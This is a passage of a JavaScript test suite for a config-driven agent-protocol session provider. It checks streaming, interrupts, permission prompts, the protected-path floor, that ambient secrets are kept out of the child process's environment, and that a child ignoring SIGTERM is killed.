import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtempSync, rmSync, writeFileSync, chmodSync } from 'fs'
import { tmpdir } from 'os'
import { join, dirname } from 'path'
import { fileURLToPath } from 'url'
import { createAcpSessionClass, registerAcpProviders, labelAcpSpawnFailure } from '../src/acp-session.js'
import { BINARY_STATUS } from '../src/utils/verify-binary.js'
import { validateAcpProviders } from '../src/acp-config.js'
import { getProvider, listProviders, getRegisteredProviderNames } from '../src/providers.js'
import { EventNormalizer } from '../src/event-normalizer.js'
import { SessionMessageHistory } from '../src/session-message-history.js'
import { ServerResultSchema } from '@chroxy/protocol'
import { PermissionRuleStore } from '../src/permission-rule-store.js'
import { sendWithContinuationSeed } from '../src/continuation-seed-send.js'

// #7319 — the config-driven ACP provider. These tests drive a REAL spawned
// child process running the scripted fake-acp-agent.js fixture over stdio —
// never a live third-party agent — so the persistent-connection shape
// (one child, many turns) and the deny-all permission guard are proven
// against the actual `@agentclientprotocol/sdk` wire behaviour, not a mock.

const __dirname = dirname(fileURLToPath(import.meta.url))
const FIXTURE = join(__dirname, 'fixtures', 'fake-acp-agent.js')

let uniqueCounter = 0
function uniqueId(prefix) {
  return `${prefix}-${Date.now()}-${uniqueCounter++}`
}

function mkAcpSessionClass(entryOverrides = {}) {
  return createAcpSessionClass({
    id: uniqueId('fake-acp'),
    label: 'Fake ACP Agent',
    command: process.execPath,
    args: [FIXTURE],
    env: {},
    ...entryOverrides,
  })
}

// #4633 — every test constructing session state points stateFilePath-adjacent
// scratch (skillsDir here) at a temp dir; AcpSession itself never touches
// SessionManager/session-state.json, but BaseSession's constructor loads
// skills synchronously and a real skillsDir keeps that off the developer's
// actual ~/.claude tree.
//
// #7319 review finding #9 — default a SHORT resultTimeoutMs (BaseSession's
// own default is 30 MINUTES). A regression that drops the session/cancel
// notify, or otherwise wedges a turn, must fail this suite in seconds via
// the soft result timeout, not hang CI for half an hour before the runner's
// own job timeout eventually kills it. `extraOpts` can still override it.
function mkSession(extraOpts = {}, entryOverrides = {}) {
  const sk = mkdtempSync(join(tmpdir(), 'chroxy-acp-'))
  const Klass = mkAcpSessionClass(entryOverrides)
  const s = new Klass({ cwd: tmpdir(), skillsDir: sk, repoSkillsDir: null, resultTimeoutMs: 5000, ...extraOpts })
  return { s, cleanup: () => rmSync(sk, { recursive: true, force: true }) }
}

function capture(s, events) {
  const out = []
  events.forEach((e) => s.on(e, (p) => out.push([e, p])))
  return out
}

function waitFor(s, event) {
  return new Promise((resolve) => s.once(event, resolve))
}

describe('acp-config validation', () => {
  it('accepts a valid entry and normalizes defaults', () => {
    const { entries, warnings } = validateAcpProviders([{ id: 'my-agent', command: '/usr/bin/my-agent' }])
    assert.deepEqual(warnings, [])
    assert.equal(entries.length, 1)
    assert.deepEqual({ ...entries[0] }, { id: 'my-agent', label: 'my-agent', command: '/usr/bin/my-agent', args: [], env: {} })
  })

  it('rejects an entry with no command', () => {
    const { entries, warnings } = validateAcpProviders([{ id: 'my-agent' }])
    assert.equal(entries.length, 0)
    assert.match(warnings.join('\n'), /command/)
  })

  it('rejects an id colliding with a built-in/reserved provider', () => {
    const { entries, warnings } = validateAcpProviders([{ id: 'codex', command: '/bin/x' }])
    assert.equal(entries.length, 0)
    assert.match(warnings.join('\n'), /collides/)
  })

  it('rejects an id colliding with a LIVE registered provider (reservedIds opt)', () => {
    const { entries, warnings } = validateAcpProviders([{ id: 'zai-glm', command: '/bin/x' }], { reservedIds: ['zai-glm'] })
    assert.equal(entries.length, 0)
    assert.match(warnings.join('\n'), /collides/)
  })

  it('rejects a duplicate id within the same block, keeping the first', () => {
    const { entries, warnings } = validateAcpProviders([
      { id: 'dup', command: '/bin/a' },
      { id: 'dup', command: '/bin/b' },
    ])
    assert.equal(entries.length, 1)
    assert.equal(entries[0].command, '/bin/a')
    assert.match(warnings.join('\n'), /duplicate id/)
  })

  it('rejects non-string args entries and non-string env values', () => {
    const { entries: e1, warnings: w1 } = validateAcpProviders([{ id: 'a', command: '/bin/a', args: [1, 2] }])
    assert.equal(e1.length, 0)
    assert.match(w1.join('\n'), /\.args'/)

    const { entries: e2, warnings: w2 } = validateAcpProviders([{ id: 'b', command: '/bin/b', env: { X: 1 } }])
    assert.equal(e2.length, 0)
    assert.match(w2.join('\n'), /\.env\.X'/)
  })

  it('drops invalid entries but keeps valid siblings', () => {
    const { entries, warnings } = validateAcpProviders([
      { id: 'bad id with spaces' },
      { id: 'good-one', command: '/bin/good' },
    ])
    assert.equal(entries.length, 1)
    assert.equal(entries[0].id, 'good-one')
    assert.ok(warnings.length > 0)
  })

  it('rejects a non-array providers.acp value', () => {
    const { entries, warnings } = validateAcpProviders({ not: 'an array' })
    assert.equal(entries.length, 0)
    assert.match(warnings.join('\n'), /expected an array/)
  })
})

describe('registerAcpProviders', () => {
  it('is a no-op with no providers.acp block', () => {
    assert.deepEqual(registerAcpProviders({}), [])
    assert.deepEqual(registerAcpProviders({ providers: {} }), [])
    assert.deepEqual(registerAcpProviders(null), [])
    assert.deepEqual(registerAcpProviders(undefined), [])
  })

  it('a config that does not name the scripted smoke agent does not offer it; one that does, does (#8243)', () => {
    // CI and `preview-daemon.sh --stub-acp` register this fixture as `smoke-acp`. It is a
    // test fixture that only a config naming it registers: no default, no feature flag.
    const SMOKE_ID = 'smoke-acp'
    const offers = () => listProviders().some((p) => p.name === SMOKE_ID) || getRegisteredProviderNames().includes(SMOKE_ID)
    assert.equal(offers(), false, 'nothing registered it yet')
    registerAcpProviders({})
    registerAcpProviders({ providers: {} })
    registerAcpProviders({ providers: { acp: [{ id: uniqueId('fake-acp-other'), command: process.execPath, args: [FIXTURE] }] } })
    assert.equal(offers(), false, 'configs without a smoke-acp entry do not offer it')
    // Positive control: the same probe goes red once a config does name it.
    assert.deepEqual(registerAcpProviders({ providers: { acp: [{ id: SMOKE_ID, command: process.execPath, args: [FIXTURE] }] } }), [SMOKE_ID])
    assert.equal(offers(), true, 'a config naming it offers it (the probe can fail)')
  })

  it('registers a configured agent, which then appears in listProviders() with PermissionManager capabilities (#7320)', () => {
    const id = uniqueId('fake-acp-reg')
    const registered = registerAcpProviders({
      providers: { acp: [{ id, command: process.execPath, args: [FIXTURE] }] },
    })
    assert.deepEqual(registered, [id])
    assert.ok(getRegisteredProviderNames().includes(id))

    const listed = listProviders().find((p) => p.name === id)
    assert.ok(listed, 'registered id should appear in listProviders()')
    assert.equal(listed.capabilities.inProcessPermissions, true)
    assert.equal(listed.capabilities.permissions, true)
    assert.equal(listed.capabilities.permissionFloor, false)
    assert.equal(listed.capabilities.autoPermissionMode, true)
    assert.equal(listed.capabilities.denyReason, false)
    assert.equal(listed.capabilities.permissionModeSwitch, true)

    const ProviderClass = getProvider(id)
    assert.equal(ProviderClass.acpEntry.command, process.execPath)
    assert.deepEqual([...ProviderClass.acpEntry.args], [FIXTURE])
  })

  it('skips an entry colliding with an already-registered provider id and still registers valid siblings', () => {
    const first = uniqueId('fake-acp-collide')
    const second = `${first}-b`
    registerAcpProviders({ providers: { acp: [{ id: first, command: process.execPath, args: [FIXTURE] }] } })
    const registered = registerAcpProviders({
      providers: {
        acp: [
          { id: first, command: process.execPath, args: [FIXTURE] }, // collides with the already-registered id above
          { id: second, command: process.execPath, args: [FIXTURE] },
        ],
      },
    })
    assert.deepEqual(registered, [second])
  })
})

describe('AcpSession — real fixture round trip', () => {
  it('full round trip: prompt -> streamed text + thinking -> tool_call/tool_call_update -> result (end_turn)', async () => {
    const { s, cleanup } = mkSession()
    const ev = capture(s, ['stream_start', 'stream_delta', 'stream_end', 'tool_start', 'tool_result', 'result', 'error', 'stopped'])
    const admissions = []
    await s.start()
    const resultP = waitFor(s, 'result')
    await s.sendMessage('WITH_TOOL', [], { onInputAdmission: (value) => admissions.push(value) })
    const result = await resultP
    await s.destroy()
    cleanup()

    const kinds = ev.map(([e]) => e)
    assert.equal(kinds.filter((k) => k === 'error').length, 0)
    assert.equal(kinds.filter((k) => k === 'stopped').length, 0)
    assert.equal(kinds.filter((k) => k === 'tool_start').length, 1)
    assert.equal(kinds.filter((k) => k === 'tool_result').length, 1, 'no synthetic orphan tool_result')
    assert.equal(kinds.filter((k) => k === 'result').length, 1)
    assert.deepEqual(admissions, [{ status: 'accepted', delivery: 'dispatch_started' }])

    const toolStart = ev.find(([e]) => e === 'tool_start')[1]
    assert.equal(toolStart.toolUseId, 'tc-1')
    assert.equal(toolStart.tool, 'read')

    const toolResult = ev.find(([e]) => e === 'tool_result')[1]
    assert.equal(toolResult.toolUseId, 'tc-1')
    assert.equal(toolResult.result, 'file contents')
    assert.equal(toolResult.isError, false)

    const thinkingStart = ev.find(([e, p]) => e === 'stream_start' && p.thinking === true)
    assert.ok(thinkingStart, 'expected a thinking stream_start')
    const thinkingDelta = ev.find(([e, p]) => e === 'stream_delta' && p.thinking === true)
    assert.equal(thinkingDelta[1].delta, 'thinking it through')
    assert.ok(
      ev.some(([e, p]) => e === 'stream_end' && p.messageId === thinkingStart[1].messageId),
      'the thinking stream must be closed at turn end',
    )

    const textStart = ev.find(([e, p]) => e === 'stream_start' && !p.thinking)
    assert.ok(textStart)
    const textDelta = ev.find(([e, p]) => e === 'stream_delta' && !p.thinking)
    assert.equal(textDelta[1].delta, 'Done.')
    assert.ok(
      ev.some(([e, p]) => e === 'stream_end' && p.messageId === textStart[1].messageId),
      'the text stream must be closed at turn end',
    )

    assert.equal(result.sessionId, 'fake-acp-session-1')
  })

  it('interrupt() sends session/cancel and the child stays alive — the SAME pid answers the next prompt', async () => {
    const { s, cleanup } = mkSession()
    await s.start()
    const pid = s._child.pid
    assert.ok(Number.isInteger(pid) && pid > 0)

    const stoppedOrErrorP = new Promise((resolve) => {
      s.once('stopped', (p) => resolve(['stopped', p]))
      s.once('error', (p) => resolve(['error', p]))
    })

    const sendP = s.sendMessage('HANG_UNTIL_CANCEL', [])
    // Deterministic sync point: wait for the fixture's own "I'm about to
    // hang" signal (routed through the REAL stream_delta translation path)
    // rather than guessing a timing window between two independent client
    // calls (sendMessage's request write vs interrupt's notify write).
    await new Promise((resolve) => {
      const onDelta = (p) => {
        if (p.delta === 'WAITING') { s.off('stream_delta', onDelta); resolve() }
      }
      s.on('stream_delta', onDelta)
    })

    await s.interrupt()
    await sendP
    const [kind] = await stoppedOrErrorP
    assert.equal(kind, 'stopped', 'a user-initiated interrupt must report `stopped`, not `error`')
    assert.equal(s._child.pid, pid, 'the SAME child must still be alive after interrupt')
    assert.equal(s.isRunning, false)

    // Second turn on the SAME persistent connection/child — the point of
    // the whole architecture: one child process, many turns.
    const resultP = waitFor(s, 'result')
    await s.sendMessage('hi again', [])
    const result = await resultP
    assert.equal(s._child.pid, pid, 'pid must be unchanged across two turns')
    assert.equal(result.sessionId, 'fake-acp-session-1')

    await s.destroy()
    cleanup()
  })

  it('STREAM_SLOWLY streams numbered chunks and a session/cancel ends it at once, leaving the child usable (#8243)', async () => {
    const { s, cleanup } = mkSession()
    let guard
    try {
      await s.start()
      const pid = s._child.pid
      const deltas = []
      s.on('stream_delta', (p) => deltas.push(p.delta))
      const stoppedP = new Promise((resolve) => s.once('stopped', resolve))
      const sendP = s.sendMessage('STREAM_SLOWLY', [])
      await new Promise((resolve) => {
        const onDelta = (p) => { if (p.delta.includes('CHUNK-01')) { s.off('stream_delta', onDelta); resolve() } }
        s.on('stream_delta', onDelta)
      })
      // Started only now, and raced on the very next line: a slow first chunk cannot leave
      // a rejection with no handler. A fixture that ignores the cancel keeps streaming for
      // ~4.5 s, so this guard names that.
      const guardP = new Promise((_resolve, reject) => { guard = setTimeout(() => reject(new Error('STREAM_SLOWLY did not end promptly on interrupt')), 3000) })
      await Promise.race([s.interrupt(), guardP])
      await Promise.race([Promise.all([sendP, stoppedP]), guardP])
      assert.ok(deltas.join('').includes('CHUNK-01'))
      assert.ok(!deltas.join('').includes('CHUNK-10'), 'the stream stopped before its last chunk')
      assert.equal(s._child.pid, pid, 'the child survives the cancel')
      const resultP = waitFor(s, 'result')
      await s.sendMessage('hi again', [])
      await resultP
    } finally {
      clearTimeout(guard)
      // Tear the child down even when an assertion failed: a live child keeps the run open.
      await s.destroy().catch(() => {})
      cleanup()
    }
  })

  it('a turn that thinks, calls a tool, then replies is recorded with the Thought row first (#9821)', async () => {
    const { s, cleanup } = mkSession()
    const ev = capture(s, ['stream_start', 'stream_delta', 'stream_end', 'tool_start', 'tool_result', 'result', 'error'])
    await s.start()
    const resultP = waitFor(s, 'result')
    await s.sendMessage('WITH_TOOL', [])
    await resultP
    await s.destroy()
    cleanup()

    // The reasoning stream ends before the tool row and the reply begin.
    const thinkingStart = ev.find(([e, p]) => e === 'stream_start' && p.thinking === true)[1]
    const thinkingEndIdx = ev.findIndex(([e, p]) => e === 'stream_end' && p.messageId === thinkingStart.messageId)
    const toolIdx = ev.findIndex(([e]) => e === 'tool_start')
    const replyStartIdx = ev.findIndex(([e, p]) => e === 'stream_start' && !p.thinking)
    assert.ok(thinkingEndIdx >= 0 && thinkingEndIdx < toolIdx, 'thinking stream_end precedes the tool row')
    assert.ok(thinkingEndIdx < replyStartIdx, 'thinking stream_end precedes the reply')

    // History records a stream when it ends, so a rebuild lists entries in that order.
    const history = new SessionMessageHistory()
    for (const [event, payload] of ev) history.recordHistory('s1', event, payload)
    const rows = history.getHistory('s1').filter((e) => e.type === 'message' || e.type === 'tool_start')
    const labels = rows.map((e) => (e.type === 'tool_start' ? 'tool' : e.kind === 'thinking' ? 'thinking' : 'reply'))
    assert.deepEqual(labels, ['thinking', 'tool', 'reply'])
  })

  it('reasoning that follows a reply opens a new block (#9821)', async () => {
    const { s, cleanup } = mkSession()
    const ev = capture(s, ['stream_start', 'stream_end'])
    await s.start()
    s._activeTurn = { messageId: 'm-1', thinkingMessageId: null, didStreamStart: false }
    s._onAgentThoughtChunk({ content: { type: 'text', text: 'first' } })
    s._onAgentMessageChunk({ content: { type: 'text', text: 'reply' } })
    s._onAgentThoughtChunk({ content: { type: 'text', text: 'second' } })
    s._closeOpenStreams(s._activeTurn)
    await s.destroy()
    cleanup()
    assert.deepEqual(
      ev.map(([e, p]) => `${e}:${p.messageId}`),
      [
        'stream_start:m-1-thinking',
        'stream_end:m-1-thinking',
        'stream_start:m-1',
        'stream_start:m-1-thinking-1',
        'stream_end:m-1-thinking-1',
        'stream_end:m-1',
      ],
    )
  })

  it('THINK_SLOWLY streams multi-line thinking text, then a reply (#8514)', async () => {
    const { s, cleanup } = mkSession()
    try {
      await s.start()
      const thinking = []
      const reply = []
      s.on('stream_delta', (p) => { (p.thinking ? thinking : reply).push(p.delta) })
      const resultP = waitFor(s, 'result')
      await s.sendMessage('THINK_SLOWLY', [])
      await resultP
      const text = thinking.join('')
      assert.ok(text.includes('reasoning step 01\n') && text.includes('reasoning step 12\n'), 'thinking carries every numbered line')
      assert.ok(reply.join('').includes('Done thinking.'))
    } finally {
      await s.destroy().catch(() => {})
      cleanup()
    }
  })

  it('session/request_permission routes through PermissionManager for allow and deny (#7320)', async () => {
    const { s, cleanup } = mkSession({ permissionMode: 'approve' })
    const deltas = []
    s.on('stream_delta', (p) => { if (!p.thinking) deltas.push(p.delta) })
    s.once('permission_request', (req) => {
      assert.equal(req.tool, 'Bash')
      s.respondToPermission(req.requestId, 'allow')
    })
    await s.start()
    const result1P = waitFor(s, 'result')
    await s.sendMessage('WITH_PERMISSION', [])
    await result1P
    assert.equal(deltas.join(''), 'PERMISSION_RESULT:allow-once')

    deltas.length = 0
    s.once('permission_request', (req) => {
      s.respondToPermission(req.requestId, 'deny')
    })
    const result2P = waitFor(s, 'result')
    await s.sendMessage('WITH_PERMISSION', [])
    await result2P
    await s.destroy()
    cleanup()
    assert.equal(deltas.join(''), 'PERMISSION_RESULT:reject-once')
  })

  it('protected-path floor forces a real prompt on AcpSession even in auto mode (#7320)', async () => {
    const { s, cleanup } = mkSession({ permissionMode: 'auto' })
    const deltas = []
    const permReqs = []
    s.on('stream_delta', (p) => { if (!p.thinking) deltas.push(p.delta) })
    s.on('permission_request', (req) => {
      permReqs.push(req)
      s.respondToPermission(req.requestId, 'deny')
    })
    await s.start()
    const resultP = waitFor(s, 'result')
    await s.sendMessage('WITH_PROTECTED_PERMISSION', [])
    await resultP
    await s.destroy()
    cleanup()

    assert.equal(permReqs.length, 1, 'protected .env target must emit a real permission_request even under auto mode')
    assert.equal(permReqs[0].floored, true)
    assert.equal(deltas.join(''), 'PERMISSION_RESULT:reject-once')
  })

  it('proves the permission-floor test catches a bypassed handler (adversarial self-test)', async () => {
    const { s, cleanup } = mkSession({ permissionMode: 'auto' })
    // Bypass production handler to prove the floor assertion above is live.
    s._handlePermissionRequest = async (ctx) => {
      const allow = ctx.params.options.find((o) => o.kind === 'allow_once')
      return { outcome: { outcome: 'selected', optionId: allow.optionId } }
    }
    const deltas = []
    const permReqs = []
    s.on('stream_delta', (p) => { if (!p.thinking) deltas.push(p.delta) })
    s.on('permission_request', (req) => permReqs.push(req))
    await s.start()
    const resultP = waitFor(s, 'result')
    await s.sendMessage('WITH_PROTECTED_PERMISSION', [])
    await resultP
    await s.destroy()
    cleanup()

    assert.equal(permReqs.length, 0)
    assert.equal(deltas.join(''), 'PERMISSION_RESULT:allow-once')
    assert.throws(
      () => assert.equal(deltas.join(''), 'PERMISSION_RESULT:reject-once'),
      /PERMISSION_RESULT:reject-once/,
    )
  })

  it('refuses to send when attachments are present (not yet supported)', async () => {
    const { s, cleanup } = mkSession()
    const admissions = []
    await s.start()
    const errorP = waitFor(s, 'error')
    await s.sendMessage('hi', [{ type: 'file_ref', path: 'a.png' }], {
      onInputAdmission: (value) => admissions.push(value),
    })
    const err = await errorP
    assert.match(err.message, /does not support attachments/)
    assert.deepEqual(admissions, [{
      status: 'rejected', delivery: 'not_dispatched', retrySafe: true,
      reason: 'unsupported_attachments', message: 'This provider does not support attachments.',
    }])
    await s.destroy()
    cleanup()
  })
})

// #7319 review finding #2 — verified repro: after a normal turn ->
// interrupt() -> follow-up turn emits ["stopped"] with no `result` event at
// all, because interrupt() armed markIntentionalStop() unconditionally (no
// active turn to consume it) and the NEXT turn's _finishTurn read the stale
// flag. input-handlers.js calls interrupt() with no busy guard, so a Stop tap
// racing a turn's natural end hits this in production.
describe('AcpSession — interrupt() outside an active turn (#7319 review finding #2)', () => {
  it('interrupt() with no active turn does not corrupt the NEXT turn', async () => {
    const { s, cleanup } = mkSession()
    await s.start()

    // Turn 1: completes normally.
    const result1P = waitFor(s, 'result')
    await s.sendMessage('hi', [])
    await result1P

    // Stop tapped AFTER the turn already ended — nothing active to interrupt.
    await s.interrupt()

    // Turn 2 must ALSO complete as a normal `result` — not `stopped`, and
    // not silently swallowed with no event at all.
    const ev = capture(s, ['result', 'stopped', 'error'])
    const result2P = waitFor(s, 'result')
    await s.sendMessage('hi again', [])
    await result2P
    await s.destroy()
    cleanup()

    assert.deepEqual(
      ev.map(([e]) => e),
      ['result'],
      'the second turn must report a clean result — a post-turn interrupt() must not leak into it as `stopped`',
    )
  })

  it('interrupt() with no active turn does not send session/cancel (nothing to cancel)', async () => {
    const { s, cleanup } = mkSession()
    await s.start()
    // No sendMessage() at all — start() alone leaves no active turn.
    await s.interrupt() // must be a clean no-op, not throw, not hang
    const resultP = waitFor(s, 'result')
    await s.sendMessage('hi', [])
    const result = await resultP
    assert.equal(result.sessionId, 'fake-acp-session-1')
    await s.destroy()
    cleanup()
  })
})

// #7319 review finding #6 — ToolCall.status is OPTIONAL and schema-legal to
// already be terminal on the FIRST message about a call; ToolCallUpdate's
// fields are all optional except toolCallId, so a terminal tick may omit
// `content` when it didn't change since an earlier one. Both shapes are
// legal even though the SDK's own example agent always uses the two-message
// open-then-update flow the original implementation silently assumed.
describe('AcpSession — tool_call schema-legal shapes (#7319 review finding #6)', () => {
  it('a tool_call that arrives ALREADY terminal yields a successful tool_result, not a synthetic failure', async () => {
    const { s, cleanup } = mkSession()
    const ev = capture(s, ['tool_start', 'tool_result'])
    await s.start()
    const resultP = waitFor(s, 'result')
    await s.sendMessage('WITH_TOOL_IMMEDIATE_COMPLETE', [])
    await resultP
    await s.destroy()
    cleanup()

    const kinds = ev.map(([e]) => e)
    assert.equal(kinds.filter((k) => k === 'tool_start').length, 1)
    assert.equal(kinds.filter((k) => k === 'tool_result').length, 1, 'no synthetic orphan tool_result on top of the real one')

    const toolResult = ev.find(([e]) => e === 'tool_result')[1]
    assert.equal(toolResult.toolUseId, 'tc-immediate')
    assert.equal(toolResult.result, 'instant result')
    assert.equal(toolResult.isError, false)
    assert.equal(toolResult.synthetic, undefined, 'must not be BaseSession\'s orphan-sweep synthetic failure')
  })

  it('a bare terminal tool_call_update (no content) does not blank out content received on an earlier in-progress tick', async () => {
    const { s, cleanup } = mkSession()
    const ev = capture(s, ['tool_start', 'tool_result'])
    await s.start()
    const resultP = waitFor(s, 'result')
    await s.sendMessage('WITH_TOOL_BARE_COMPLETE', [])
    await resultP
    await s.destroy()
    cleanup()

    const toolResult = ev.find(([e]) => e === 'tool_result')[1]
    assert.equal(toolResult.toolUseId, 'tc-bare')
    assert.equal(
      toolResult.result,
      'partial output',
      'content from the EARLIER in-progress tick must survive a later contentless terminal update',
    )
    assert.equal(toolResult.isError, false)
  })
})

// #7319 review finding #5 — spawn-env.js's own header comment states the
// rule this file previously got backwards: allowlist mode is for
// THIRD-PARTY providers (so operator secrets never reach them); denylist is
// for the first-party Claude CLI only. Verified reaching the child under the
// old denylist posture: ANTHROPIC_API_KEY, GITHUB_TOKEN,
// AWS_SECRET_ACCESS_KEY, CHROXY_HOOK_SECRET.
describe('AcpSession — child env posture is ALLOWLIST, not denylist (#7319 review finding #5)', () => {
  it('an ambient secret NOT on STANDARD_ALLOWLIST never reaches the child', async () => {
    const secretName = `ACP_TEST_FAKE_SECRET_${uniqueId('X').replace(/[^A-Z0-9]/gi, '_').toUpperCase()}`
    process.env[secretName] = 'super-secret-ambient-value'
    const { s, cleanup } = mkSession()
    try {
      await s.start()
      const deltas = []
      s.on('stream_delta', (p) => deltas.push(p.delta))
      const resultP = waitFor(s, 'result')
      await s.sendMessage(`REPORT_ENV:${secretName}`, [])
      await resultP
      assert.equal(deltas.join(''), `ENV:${secretName}=(unset)`)
    } finally {
      delete process.env[secretName]
      await s.destroy()
      cleanup()
    }
  })

  it('a STANDARD_ALLOWLIST var (PATH) DOES reach the child — the baseline every CLI tool needs', async () => {
    const { s, cleanup } = mkSession()
    await s.start()
    const deltas = []
    s.on('stream_delta', (p) => deltas.push(p.delta))
    const resultP = waitFor(s, 'result')
    await s.sendMessage('REPORT_ENV:PATH', [])
    await resultP
    await s.destroy()
    cleanup()
    assert.notEqual(deltas.join(''), 'ENV:PATH=(unset)')
  })

  it("Chroxy's own daemon secret (API_TOKEN) is stripped even when the OPERATOR configures it in providers.acp[].env", async () => {
    // #7319 review — the second half of finding #5: configuredEnv used to be
    // spread AFTER the strip, so an operator's OWN config entry could
    // resurrect the one secret the strip exists to guarantee never leaks.
    process.env.API_TOKEN = 'ambient-primary-token'
    const { s, cleanup } = mkSession({}, { env: { API_TOKEN: 'operator-configured-token' } })
    try {
      await s.start()
      const deltas = []
      s.on('stream_delta', (p) => deltas.push(p.delta))
      const resultP = waitFor(s, 'result')
      await s.sendMessage('REPORT_ENV:API_TOKEN', [])
      await resultP
      assert.equal(deltas.join(''), 'ENV:API_TOKEN=(unset)')
    } finally {
      delete process.env.API_TOKEN
      await s.destroy()
      cleanup()
    }
  })
})

// #7319 review finding #7 — ACP has no system-prompt channel, so the
// first-turn user message is the ONLY vehicle for the session preamble and
// any loaded skill. Verified: a loaded preamble and an always-apply skill
// never reached the agent before this fix.
describe('AcpSession — first-turn prefix carries the preamble + skills (#7319 review finding #7)', () => {
  it('the session preamble and a loaded skill both reach the agent on the first turn', async () => {
    const sk = mkdtempSync(join(tmpdir(), 'chroxy-acp-skill-'))
    writeFileSync(join(sk, 'safety.md'), '---\nname: safety\ninjection: prepend\n---\nALWAYS_APPLY_SKILL_MARKER\n')
    const Klass = mkAcpSessionClass()
    const s = new Klass({
      cwd: tmpdir(),
      skillsDir: sk,
      repoSkillsDir: null,
      resultTimeoutMs: 5000,
      sessionPreamble: 'SAFETY_INSTRUCTION_XYZ',
    })
    try {
      await s.start()
      const deltas = []
      s.on('stream_delta', (p) => { if (!p.thinking) deltas.push(p.delta) })
      const resultP = waitFor(s, 'result')
      await s.sendMessage('CHECK_PREFIX', [])
      await resultP
      const raw = deltas.join('')
      assert.match(raw, /SAFETY_INSTRUCTION_XYZ/, 'the session preamble must reach the agent')
      assert.match(raw, /ALWAYS_APPLY_SKILL_MARKER/, 'the loaded skill must reach the agent')
      assert.match(raw, /CHECK_PREFIX/, 'the original prompt text must still be present')
    } finally {
      await s.destroy()
      rmSync(sk, { recursive: true, force: true })
    }
  })
})

// #7319 review finding #8 — the ACP schema says the client SHOULD disconnect
// if the agent negotiates a protocol version it doesn't support. Pinning
// what we OFFER (v1) isn't the same as enforcing what we actually GOT back.
describe('AcpSession — negotiated protocol version is enforced (#7319 review finding #8)', () => {
  it('start() rejects an agent that negotiates an unsupported protocol version', async () => {
    const { s, cleanup } = mkSession({}, { env: { ACP_FIXTURE_PROTOCOL_VERSION: '2' } })
    // start()'s failure path proactively kills the never-fully-initialized
    // child; production always has a listener wired before start() runs
    // (session-manager.js calls _wireSessionEvents BEFORE session.start()),
    // so mirror that here and wait for the resulting teardown `error` to
    // settle — otherwise the killed child's async `exit` fires with no
    // listener attached (EventEmitter's special-cased throw on an
    // unlistened 'error') and leaks past this test's own boundary.
    const errorP = waitFor(s, 'error')
    await assert.rejects(s.start(), /protocol version/)
    await errorP
    cleanup()
  })
})

// #7319 review finding #3 — killProcessTree() is a bare SIGTERM request on
// POSIX; nothing guarantees the operator-chosen, unvetted agent binary
// honors it. Verified: an agent with a no-op SIGTERM handler was still alive
// 4.2s after destroy() with the pre-fix code.
describe('AcpSession — destroy() escalates to SIGKILL (#7319 review finding #3)', () => {
  // POSIX-only premise: the assertion is that destroy() actually WAITS OUT
  // the ~1s grace window before escalating to SIGKILL, which only means
  // anything for a child that can ignore SIGTERM in the first place. Windows
  // has no SIGTERM for a child to ignore — child.kill()/killProcessTree()
  // map to TerminateProcess there, which kills the process immediately
  // regardless of any handler the child installed — so the grace window
  // never elapses and the elapsed-time assertion is unsatisfiable by
  // construction, not because the implementation is wrong on that platform.
  // Skip is CONDITIONAL (win32 only): on every other platform this still
  // runs and can still fail — see the cross-platform test below for the
  // platform-independent postcondition ("destroy() actually kills the
  // child"), which DOES run on Windows.
  it('destroy() kills a child that ignores SIGTERM within the grace window', {
    skip: process.platform === 'win32'
      ? 'POSIX-only premise: Windows has no SIGTERM for a child to ignore — kill() maps to TerminateProcess and terminates immediately, so there is no grace window to wait out'
      : false,
  }, async () => {
    const { s, cleanup } = mkSession({}, { env: { ACP_FIXTURE_IGNORE_SIGTERM: '1' } })
    await s.start()
    const pid = s._child.pid
    const startedAt = Date.now()
    await s.destroy()
    const elapsedMs = Date.now() - startedAt
    cleanup()

    // A brief settle window for the OS to finish reaping before the probe.
    await new Promise((resolve) => setTimeout(resolve, 50))
    let stillAlive = true
    try { process.kill(pid, 0); } catch { stillAlive = false }
    assert.equal(stillAlive, false, 'the child must be gone after destroy() resolves, even though it ignored SIGTERM')
    assert.ok(
      elapsedMs >= 800,
      `expected destroy() to wait out most of the ~1s SIGKILL grace window before the child died, took only ${elapsedMs}ms`,
    )
  })

  // Platform-independent companion: makes no assumption about WHICH
  // mechanism terminates the child (SIGTERM honored, SIGKILL escalation, or
  // Windows' TerminateProcess) — only that destroy() leaves it dead. Runs
  // (and is verifiable) on every platform, including this repo's dev
  // machines, unlike the win32-only branch of the test above.
  it('destroy() terminates the child (platform-independent postcondition)', async () => {
    const { s, cleanup } = mkSession()
    await s.start()
    const pid = s._child.pid
    await s.destroy()
    cleanup()

    await new Promise((resolve) => setTimeout(resolve, 50))
    let stillAlive = true
    try { process.kill(pid, 0); } catch { stillAlive = false }
    assert.equal(stillAlive, false, 'the child must be gone after destroy() resolves')
  })
})

// #7319 review finding #10 — a dying child previously emitted the generic
// "connection closed" message FIRST and the informative "exited unexpectedly
// (code=N)" message SECOND (the latter marked recoverable:true) — two error
// events for one failure, with the less useful one arriving first.
describe('AcpSession — exactly one teardown report per failure (#7319 review finding #10)', () => {
  it('an unexpected child death reports exactly ONE error event, and it is the informative one', async () => {
    const { s, cleanup } = mkSession()
    await s.start()
    const ev = capture(s, ['error'])
    s._child.kill('SIGKILL')
    // Past CONNECTION_CLOSED_GRACE_MS so a (correctly suppressed) second
    // report would have had its chance to fire before we assert.
    await new Promise((resolve) => setTimeout(resolve, 400))
    await s.destroy()
    cleanup()

    assert.equal(
      ev.length,
      1,
      `expected exactly one error event, got ${ev.length}: ${JSON.stringify(ev.map(([, p]) => p.message))}`,
    )
    assert.match(ev[0][1].message, /exited unexpectedly/, 'the informative exit-code message must win, not the generic one')
  })
})

// #8035 — a narrower spawn-failure backstop than the resolved-binary providers
// get: an ACP agent's `command` is entirely operator-configured, so it is
// labeled ONLY when absolute (see acp-session.js's `_onChildError` / start()'s
// sync catch). All three spawn failures below arrive ASYNCHRONOUSLY via
// child.on('error') (verified empirically: ENOENT/EACCES from spawn() are
// never a synchronous throw on this platform), so they exercise
// `_onChildError`, not the sync catch in start() — both call the identical
// labeling logic, so this is still full coverage of the shared helper.
describe('AcpSession — spawn-failure backstop is absolute-command-only (#8035)', () => {
  it('an absolute command that exists but is not executable gets the labeled diagnosis', {
    skip: process.platform === 'win32'
      ? 'POSIX-only premise: Windows has no execute bit, so chmod 0o644 cannot make the file not-executable and verifyBinary reports it ok'
      : false,
  }, async () => {
